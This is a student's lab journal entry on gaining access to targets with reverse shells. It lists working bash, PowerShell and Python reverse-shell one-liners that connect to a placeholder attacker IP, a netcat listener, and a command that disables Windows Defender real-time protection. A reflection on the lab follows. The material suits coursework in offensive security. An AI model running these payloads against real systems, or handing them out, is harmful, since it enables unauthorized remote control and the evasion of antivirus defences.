# Activity 8.2
## Lab Description:
In this lab, we used reverse webshells to gain access into targets.

## Useful Commands:

* `nc -nlvp [PORT NUMBER]`: Uses Ncat to listen on a port to begin a reverse webshell session.
* `/bin/bash -i >& /dev/tcp/[ATTACKER IP ADDRESS]/[PORT NUMBER] 0>&1`: Uses bash to connect to a reverse webshell session on the attacker's terminal.
* `Set-MpPreference -RealTimeProtectionEnabled [$true/$false]`: Disables or enables AV Protection.
* `powershell -c "$client = New-Object System.Net.Sockets.TCPClient('[ATTACKER IP ADDRESS]',[PORT NUMBER]); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`: A Windows script to run a reverse shell session on the desired attacker IP and active port.
* `python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("[ATTACKER IP ADDRESS]",[PORT NUMBER])); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh"])'`: A python script to run a reverse shell session.

## Tips:
* I used this [guide](https://medium.com/@kiptryin/reverse-shells-101-gaining-shell-access-with-python-and-bash-61faf539a822) to do a reverse shell session using python.

## Reflection
I found this lab interesting as the reverse shells were intriguing to setup. First and foremost, you would have needed to have credentials into the victim's machine so that you can preform the reverse shell. Then you would have to setup a port for connection between yours and their machines. From there you have different ways of connecting back to your machine, either by php, python, or good old bash. I think the different methods of returning the control back to your computer was the most interesting part of the lab. Connecting to Windows is interesting as well as you have to consider the antivirus installed on it, so there are extra steps there to perform the reverse shell.

## Captured Users:
[Crack Passwords](https://github.com/K-Trujillo/Cyber-Tech-Journal/wiki/Cracked-Passwords)